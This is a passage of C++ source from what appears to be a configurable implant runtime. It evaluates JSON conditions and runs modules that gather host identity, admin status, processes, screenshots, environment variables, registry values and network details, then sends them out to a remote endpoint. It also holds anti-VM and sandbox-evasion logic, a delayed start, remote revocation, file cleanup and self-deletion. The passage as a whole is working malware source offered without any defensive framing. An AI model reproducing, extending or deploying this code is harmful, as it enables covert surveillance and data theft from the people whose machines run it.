    if (!opv || opv->type != JVal::STR) return false;
    std::string op = opv->str;
    if (op == "and" || op == "or") {
        const JVal* nodes = node.get("nodes");
        if (!nodes || nodes->type != JVal::ARR || nodes->arr.empty()) return false;
        if (op == "and") {
            for (const auto& n : nodes->arr) if (!eval_condition(n, records)) return false;
            return true;
        }
        for (const auto& n : nodes->arr) if (eval_condition(n, records)) return true;
        return false;
    }
    if (op == "not") {
        const JVal* nodes = node.get("nodes");
        if (!nodes || nodes->type != JVal::ARR || nodes->arr.size() != 1) return false;
        return !eval_condition(nodes->arr[0], records);
    }
    bool ci = false;
    if (const JVal* civ = node.get("case_insensitive")) ci = civ->as_bool(false);
    JVal lv, rv;
    bool lfound = resolve_operand_val(node.get("lhs"), records, lv);
    bool rfound = false;
    const JVal* rhs = node.get("rhs");
    if (rhs) {
        if (rhs->type == JVal::OBJ && rhs->size() == 1 && rhs->get("field")) {
            rfound = resolve_operand_val(rhs, records, rv);
        } else {
            rv = *rhs;
            rfound = true;
        }
    }
    if (op == "exists") return lfound;
    if (op == "eq") return lfound && rfound && lv.type != JVal::NUL && rv.type != JVal::NUL && values_equal_cpp(lv, rv, ci);
    if (op == "neq") {
        if (!lfound) return rfound && rv.type != JVal::NUL;
        if (!rfound) return lv.type != JVal::NUL;
        if (lv.type == JVal::NUL || rv.type == JVal::NUL) return (lv.type == JVal::NUL) != (rv.type == JVal::NUL);
        return !values_equal_cpp(lv, rv, ci);
    }
    if (op == "contains") {
        if (!lfound || !rfound || lv.type != JVal::STR || rv.type != JVal::STR) return false;
        std::string ls = ci ? ascii_lower(lv.str) : lv.str;
        std::string rs = ci ? ascii_lower(rv.str) : rv.str;
        return ls.find(rs) != std::string::npos;
    }
    if (op == "regex") {
        if (!lfound || !rfound || lv.type != JVal::STR || rv.type != JVal::STR) return false;
        try {
            std::regex re(rv.str);
            return std::regex_search(lv.str, re);
        } catch (...) {
            return false;
        }
    }
    if (op == "gt" || op == "gte" || op == "lt" || op == "lte") {
        if (!lfound || !rfound || lv.type != JVal::NUM || rv.type != JVal::NUM) return false;
        long long a = 0, b = 0;
        if (!parse_i64_strict(lv.num, a) || !parse_i64_strict(rv.num, b)) return false;
        if (op == "gt") return a > b;
        if (op == "gte") return a >= b;
        if (op == "lt") return a < b;
        return a <= b;
    }
    return false;
}

// ── Module execution ───────────────────────────────────────────────────
inline std::vector<std::string> string_array(const JVal* v) {
    std::vector<std::string> out;
    if (v && v->type == JVal::ARR) {
        for (const auto& it : v->arr) if (it.type == JVal::STR) out.push_back(it.str);
    }
    return out;
}

inline void emit_record(Sink& sink, const Record& rec) {
    if (!rec.fields.empty()) sink.emit(rec);
}

inline void run_module(const JVal& mod, Sink& sink) {
    const JVal* idv = mod.get("id");
    const JVal* typev = mod.get("type");
    const JVal* params = mod.get("params");
    if (!idv || !typev) return;
    std::string instance = idv->as_str();
    std::string type = typev->as_str();
    std::vector<std::string> fields = string_array(mod.get("fields"));
    auto pget = [&](const std::string& k) -> const JVal* {
        return (params && params->type == JVal::OBJ) ? params->get(k) : nullptr;
    };
    if (type == "system.identity") {
        Record rec; rec.module = instance; rec.type = type;
        if (want(fields, "hostname")) rec.fields.push_back(str_field("hostname", get_hostname()));
        if (want(fields, "username")) rec.fields.push_back(str_field("username", get_username()));
        if (want(fields, "domain")) rec.fields.push_back(str_field("domain", get_domain()));
        if (want(fields, "arch")) rec.fields.push_back(str_field("arch", get_arch()));
        if (want(fields, "is_admin")) rec.fields.push_back(bool_field("is_admin", is_admin()));
        if (want(fields, "machine_id")) rec.fields.push_back(str_field("machine_id", get_machine_id()));
        if (want(fields, "machine_id_hash")) rec.fields.push_back(str_field("machine_id_hash", get_machine_id_hash()));
        emit_record(sink, rec);
        return;
    }
    if (type == "system.os") {
        OSInfo oi = get_os_info();
        Record rec; rec.module = instance; rec.type = type;
        if (want(fields, "os_version")) rec.fields.push_back(str_field("os_version", oi.version));
        if (want(fields, "os_major")) rec.fields.push_back(int_field("os_major", oi.major));
        if (want(fields, "os_minor")) rec.fields.push_back(int_field("os_minor", oi.minor));
        if (want(fields, "os_build")) rec.fields.push_back(int_field("os_build", oi.build));
        if (want(fields, "uptime_seconds")) rec.fields.push_back(int_field("uptime_seconds", get_uptime_seconds()));
        emit_record(sink, rec);
        return;
    }
    if (type == "system.network") {
        NetInfo ni = get_net_info();
        Record rec; rec.module = instance; rec.type = type;
        if (want(fields, "mac_addresses")) rec.fields.push_back(str_field("mac_addresses", ni.macs));
        if (want(fields, "internal_ips")) rec.fields.push_back(str_field("internal_ips", ni.ips));
        if (want(fields, "gateway")) rec.fields.push_back(str_field("gateway", ni.gateway));
        if (want(fields, "dns_servers")) rec.fields.push_back(str_field("dns_servers", ni.dns));
        emit_record(sink, rec);
        return;
    }
    if (type == "process.list") {
        int limit = 200;
        bool includePath = false;
        if (const JVal* v = pget("limit"); v && v->type == JVal::NUM) limit = (int)v->as_int(200);
        if (limit < 1) limit = 1;
        if (limit > 1000) limit = 1000;
        if (const JVal* v = pget("include_path"); v && v->type == JVal::BOOL) includePath = v->b;
        if (pget("include_path") == nullptr) {
            if (fields.empty() || want(fields, "exe_path")) includePath = true;
        }
        auto procs = list_processes(limit, includePath);
        bool wantName = want(fields, "name"), wantPid = want(fields, "pid"), wantPath = want(fields, "exe_path");
        for (const auto& p : procs) {
            Record rec; rec.module = instance; rec.type = type;
            if (wantName) rec.fields.push_back(str_field("name", p.name));
            if (wantPid) rec.fields.push_back(int_field("pid", p.pid));
            if (wantPath) rec.fields.push_back(str_field("exe_path", p.path));
            emit_record(sink, rec);
        }
        return;
    }
    if (type == "screen.capture") {
        if (!has_desktop()) return;
        int quality = 75;
        std::string format = "jpeg", monitors = "all";
        if (const JVal* v = pget("quality"); v && v->type == JVal::NUM) quality = (int)v->as_int(75);
        if (const JVal* v = pget("format"); v && v->type == JVal::STR) format = v->str;
        if (const JVal* v = pget("monitors"); v && v->type == JVal::STR) monitors = v->str;
        if (format != "jpeg") return;
        std::vector<uint8_t> shot = capture_screen_jpeg(quality, monitors);
        if (shot.empty()) return;
        sink.attach("screenshots", "shot_" + random_hex(4) + ".jpg", shot);
        Record rec; rec.module = instance; rec.type = type;
        if (want(fields, "format")) rec.fields.push_back(str_field("format", "jpeg"));
        if (want(fields, "bytes")) rec.fields.push_back(int_field("bytes", (long long)shot.size()));
        if (want(fields, "monitors")) rec.fields.push_back(str_field("monitors", monitors));
        emit_record(sink, rec);
        return;
    }
    if (type == "env.get") {
        const JVal* vars = pget("variables");
        Record rec; rec.module = instance; rec.type = type;
        if (vars && vars->type == JVal::ARR) {
            for (const auto& it : vars->arr) {
                if (it.type != JVal::OBJ) continue;
                std::string key = it.get("key") ? it.get("key")->as_str() : "";
                std::string env = it.get("env") ? it.get("env")->as_str() : (key.empty() ? it.str : "");
                if (key.empty() || env.empty()) continue;
                if (want(fields, key)) rec.fields.push_back(str_field(key, get_env(env)));
            }
        }
        emit_record(sink, rec);
        return;
    }
    if (type == "fs.stat") {
        const JVal* paths = pget("paths");
        Record rec; rec.module = instance; rec.type = type;
        if (paths && paths->type == JVal::ARR) {
            for (const auto& it : paths->arr) {
                if (it.type != JVal::OBJ) continue;
                std::string key = it.get("key") ? it.get("key")->as_str() : "";
                std::string path = it.get("path") ? it.get("path")->as_str() : (key.empty() ? it.str : "");
                if (key.empty() || path.empty()) continue;
                if (want(fields, key)) rec.fields.push_back(bool_field(key, stat_path(path).exists));
            }
        }
        emit_record(sink, rec);
        return;
    }
    if (type == "registry.get") {
        const JVal* vals = pget("values");
        Record rec; rec.module = instance; rec.type = type;
        if (vals && vals->type == JVal::ARR) {
            for (const auto& it : vals->arr) {
                if (it.type != JVal::OBJ) continue;
                std::string key = it.get("key") ? it.get("key")->as_str() : "";
                std::string hive = it.get("hive") ? it.get("hive")->as_str() : "";
                std::string path = it.get("path") ? it.get("path")->as_str() : "";
                std::string name = it.get("name") ? it.get("name")->as_str() : "";
                if (key.empty() || path.empty() || name.empty()) continue;
                if (hive != "HKLM" && hive != "HKCU") continue;
                if (want(fields, key)) rec.fields.push_back(str_field(key, get_registry_string(hive, path, name)));
            }
        }
        emit_record(sink, rec);
        return;
    }
    if (type == "custom.fields") {
        const JVal* fm = pget("fields");
        Record rec; rec.module = instance; rec.type = type;
        if (fm && fm->type == JVal::OBJ) {
            for (const auto& kv : fm->obj) {
                if (want(fields, kv.first)) rec.fields.push_back(str_field(kv.first, kv.second.as_str()));
            }
        }
        emit_record(sink, rec);
        return;
    }
}

// ── Action execution ───────────────────────────────────────────────────
struct ActionResult {
    bool exit = false;
    bool failed = false;
    int code = 0;
};

inline const JVal* find_module(const JVal& program, const std::string& id) {
    const JVal* mods = program.get("modules");
    if (!mods || mods->type != JVal::ARR) return nullptr;
    for (const auto& m : mods->arr) {
        const JVal* mid = m.get("id");
        if (mid && mid->type == JVal::STR && mid->str == id) return &m;
    }
    return nullptr;
}

inline ActionResult execute_action(const JVal& action, const JVal& program, Sink& sink) {
    ActionResult ar;
    const JVal* tv = action.get("type");
    if (!tv) return ar;
    std::string type = tv->as_str();
    const JVal* params = action.get("params");
    auto pget = [&](const std::string& k) -> const JVal* {
        return (params && params->type == JVal::OBJ) ? params->get(k) : nullptr;
    };
    const ConfigPayload& cfg = config_store();
    if (type == "wait") {
        int ms = 1000;
        if (const JVal* v = pget("ms"); v && v->type == JVal::NUM) ms = (int)v->as_int(1000);
        wait_ms(ms);
        return ar;
    }
    if (type == "collect") {
        std::vector<std::string> instances = string_array(pget("instances"));
        for (const auto& id : instances) {
            const JVal* mod = find_module(program, id);
            if (mod) run_module(*mod, sink);
            if (timed_out()) break;
        }
        return ar;
    }
    if (type == "send") {
        std::string what = "both";
        if (const JVal* v = pget("what"); v && v->type == JVal::STR) what = v->str;
        if (what == "both" || what == "events") {
            if (!sink.records.empty()) {
                std::string body = records_json(sink.records);
                SendResult r = send_frame(1, cfg.payload_id, body);
                if (r == SEND_OK) {
                    sink.records.clear();
                } else if (r == SEND_REVOKED) {
                    g_revoked = true;
                } else {
                    ar.failed = true;
                }
            }
        }
        if (!g_revoked && (what == "both" || what == "artifacts")) {
            if (!sink.artifacts.empty()) {
                if (!send_pending_artifacts(cfg.payload_id, sink)) ar.failed = true;
            }
        }
        return ar;
    }
    if (type == "open_file") {
        std::string path = pget("path") ? pget("path")->as_str() : "";
        std::string args = pget("arguments") ? pget("arguments")->as_str() : "";
        if (!path.empty()) open_file_relative(path, args);
        return ar;
    }
    if (type == "show_message") {
        std::string title = pget("title") ? pget("title")->as_str() : "";
        std::string text = pget("text") ? pget("text")->as_str() : "";
        show_message(title, text);
        return ar;
    }
    if (type == "open_url") {
        std::string url = pget("url") ? pget("url")->as_str() : "";
        if (!url.empty()) open_url(url);
        return ar;
    }
    if (type == "cleanup") {
        sink.records.clear();
        sink.artifacts.clear();
        std::vector<std::string> paths = string_array(pget("paths"));
        for (const auto& p : paths) delete_file_relative(p);
        if (const JVal* ds = pget("delete_self"); ds && ds->as_bool(false)) schedule_self_delete();
        return ar;
    }
    if (type == "exit") {
        int code = 0;
        if (const JVal* v = pget("code"); v && v->type == JVal::NUM) code = (int)v->as_int(0);
        ar.exit = true;
        ar.code = code;
        return ar;
    }
    ar.failed = true;
    return ar;
}

inline int run() {
    if (!load_config()) return 11;
    const ConfigPayload& cfg = config_store();
    if (cfg.expires_at > 0 && (long long)time(NULL) > cfg.expires_at) return 0;
    const JVal& program = cfg.program;
    const JVal* runtime = program.get("runtime");
    int timeoutSec = 0;
    bool antiVM = false, waitDesktop = false;
    int sandboxSleep = 0;
    if (runtime && runtime->type == JVal::OBJ) {
        if (const JVal* v = runtime->get("anti_vm")) antiVM = v->as_bool(false);
        if (const JVal* v = runtime->get("wait_for_desktop")) waitDesktop = v->as_bool(false);
        if (const JVal* v = runtime->get("sandbox_sleep_sec")) sandboxSleep = (int)v->as_int(0);
        if (const JVal* v = runtime->get("execution_timeout_sec")) timeoutSec = (int)v->as_int(0);
    }
    set_timeout_seconds(timeoutSec);
    if (antiVM && looks_like_sandbox()) return 0;
    if (sandboxSleep > 0) wait_ms(sandboxSleep * 1000);
    if (waitDesktop) {
        for (int i = 0; i < 60 && !has_desktop(); ++i) {
            if (timed_out()) return 0;
            wait_ms(500);
        }
    }
    seq_init();
    Sink sink;
    const JVal* actions = program.get("actions");
    if (!actions || actions->type != JVal::ARR) { dbg_log("run: no actions"); return 15; }
    for (const auto& action : actions->arr) {
        if (g_revoked) return 0;
        if (timed_out()) return 0;
        if (const JVal* when = action.get("when")) {
            if (when->type == JVal::OBJ && !eval_condition(*when, sink.records)) continue;
        }
        ActionResult ar = execute_action(action, program, sink);
        if (ar.exit) return ar.code;
        if (g_revoked) return 0;
        if (ar.failed) {
            std::string onError = "abort";
            if (const JVal* oe = action.get("on_error"); oe && oe->type == JVal::STR) onError = oe->str;
            if (onError != "continue") { dbg_log("run: action failed abort"); return 14; }
        }
    }
    return 0;
}

inline void clear_pending_events(Sink& sink) { sink.records.clear(); }

} // namespace agentrt
